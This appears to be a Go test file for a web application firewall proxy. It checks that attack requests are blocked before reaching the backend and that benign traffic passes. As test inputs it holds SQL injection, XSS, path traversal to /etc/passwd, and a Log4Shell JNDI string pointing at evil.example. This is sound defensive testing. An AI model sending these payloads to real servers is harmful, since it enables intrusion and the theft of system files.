// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.

package main

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

// buildHandler is the handler run() serves, against a live upstream.
func buildHandler(t *testing.T, upstream string, o options) http.Handler {
	t.Helper()
	o.upstream = upstream
	h, err := newHandler(o, newLogger(false))
	if err != nil {
		t.Fatalf("newHandler: %v", err)
	}
	return h
}

// TestProxyBlocksAttacksAndForwardsBenign is the whole point of the binary: an
// attack is stopped at the proxy and never reaches the upstream, while a benign
// request is forwarded and its response returned unchanged. The upstream records
// whether it was reached, which is what distinguishes "blocked" from "allowed
// but the upstream happened to 404".
func TestProxyBlocksAttacksAndForwardsBenign(t *testing.T) {
	var reached int
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		reached++
		w.Header().Set("X-Upstream", "hit")
		_, _ = io.WriteString(w, "upstream saw: "+r.URL.String())
	}))
	defer upstream.Close()

	o := options{blockStatus: http.StatusForbidden, upstreamTimeo: 0}
	h := buildHandler(t, upstream.URL, o)
	front := httptest.NewServer(h)
	defer front.Close()

	cases := []struct {
		name       string
		path       string
		wantStatus int
		wantReach  bool
	}{
		{"benign", "/product?id=42", http.StatusOK, true},
		{"sqli", "/product?id=1%20UNION%20SELECT%20pw%20FROM%20users", http.StatusForbidden, false},
		{"xss", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", http.StatusForbidden, false},
		{"traversal", "/download?file=../../../../etc/passwd", http.StatusForbidden, false},
		{"wp-config", "/wp-config.php", http.StatusForbidden, false},
		{"log4shell-header", "/", http.StatusOK, true}, // header set below decides it
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			before := reached
			req, _ := http.NewRequest(http.MethodGet, front.URL+c.path, nil)
			if c.name == "log4shell-header" {
				req.Header.Set("User-Agent", "${jndi:ldap://evil.example/a}")
				c.wantStatus = http.StatusForbidden
				c.wantReach = false
			}
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				t.Fatalf("request: %v", err)
			}
			resp.Body.Close()

			if resp.StatusCode != c.wantStatus {
				t.Errorf("status = %d, want %d", resp.StatusCode, c.wantStatus)
			}
			if got := reached > before; got != c.wantReach {
				t.Errorf("upstream reached = %v, want %v", got, c.wantReach)
			}
		})
	}
}

// TestDetectOnlyForwardsEverything is the rollout path: in detect-only mode even
// an attack is forwarded, so an operator can measure what would be blocked
// before turning enforcement on. The block handler must never fire.
func TestDetectOnlyForwardsEverything(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()

	o := options{blockStatus: http.StatusForbidden, detectOnly: true}
	front := httptest.NewServer(buildHandler(t, upstream.URL, o))
	defer front.Close()

	resp, err := http.Get(front.URL + "/product?id=1%27%20OR%201=1--")
	if err != nil {
		t.Fatalf("request: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Errorf("detect-only status = %d, want 200 (attack forwarded, not blocked)", resp.StatusCode)
	}
}

// TestHealthShortCircuits confirms the liveness path answers without touching the
// upstream, so a health check does not depend on the backend being up.
func TestHealthShortCircuits(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		t.Error("upstream must not be reached for a health check")
	}))
	upstream.Close() // deliberately down: the health path must not need it

	o := options{blockStatus: http.StatusForbidden, healthPath: "/healthz"}
	front := httptest.NewServer(buildHandler(t, upstream.URL, o))
	defer front.Close()

	resp, err := http.Get(front.URL + "/healthz")
	if err != nil {
		t.Fatalf("request: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK || !strings.Contains(string(body), "ok") {
		t.Errorf("health = %d %q, want 200 ok", resp.StatusCode, body)
	}
}

// TestParseFlagsRejectsBadInput guards the operator-facing contract: a missing
// upstream and a half-configured TLS pair are errors, not silent misconfigurations.
func TestParseFlagsRejectsBadInput(t *testing.T) {
	if _, err := parseFlags(nil); err == nil {
		t.Error("expected error for missing -upstream")
	}
	if _, err := parseFlags([]string{"-upstream", "http://x", "-tls-cert", "c.pem"}); err == nil {
		t.Error("expected error for -tls-cert without -tls-key")
	}
	if _, err := parseFlags([]string{"-upstream", "http://x"}); err != nil {
		t.Errorf("valid flags rejected: %v", err)
	}
}

// TestInspectedResponses covers what a page generator sends: no Content-Length,
// or a body gwaf cannot decompress because the client offered to take one. Neither was
// inspected, although the flag says each response is.
func TestInspectedResponses(t *testing.T) {
	const leak = "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA...\n"
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/fine" {
			w.(http.Flusher).Flush()
			_, _ = io.WriteString(w, "a page")
			return
		}
		if r.URL.Path == "/chunked" {
			w.(http.Flusher).Flush()
		}
		if strings.Contains(r.Header.Get("Accept-Encoding"), "br") {
			w.Header().Set("Content-Encoding", "br")
			_, _ = io.WriteString(w, "stands for the leak, compressed")
			return
		}
		_, _ = io.WriteString(w, leak)
	}))
	defer upstream.Close()

	o := options{blockStatus: http.StatusForbidden, inspectResp: 1 << 16}
	front := httptest.NewServer(buildHandler(t, upstream.URL, o))
	defer front.Close()

	for path, want := range map[string]int{"/chunked": 403, "/sized": 403, "/fine": 200} {
		req, _ := http.NewRequest(http.MethodGet, front.URL+path, nil)
		req.Header.Set("Accept-Encoding", "gzip, br")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("%s: %v", path, err)
		}
		body, err := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != want || err != nil {
			t.Errorf("%s: status = %d, error %v, want %d", path, resp.StatusCode, err, want)
		}
		if want == 200 && string(body) != "a page" {
			t.Errorf("%s: body = %q", path, body)
		}
	}
}

// TestEventStreamIsNotHeld: an event has to arrive when it happens, inspected
// or not.
func TestEventStreamIsNotHeld(t *testing.T) {
	seen := make(chan struct{})
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream; charset=utf-8")
		_, _ = io.WriteString(w, "data: 1\n\n")
		w.(http.Flusher).Flush()
		select {
		case <-seen:
		case <-r.Context().Done():
		}
	}))
	defer upstream.Close()

	o := options{blockStatus: http.StatusForbidden, inspectResp: 1 << 16}
	front := httptest.NewServer(buildHandler(t, upstream.URL, o))
	defer front.Close()

	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Get(front.URL)
	if err != nil {
		t.Fatalf("request: %v", err)
	}
	defer resp.Body.Close()
	event := make([]byte, 9)
	if _, err := io.ReadFull(resp.Body, event); err != nil {
		t.Fatalf("the first event did not arrive while the stream was open: %v", err)
	}
	close(seen)
}
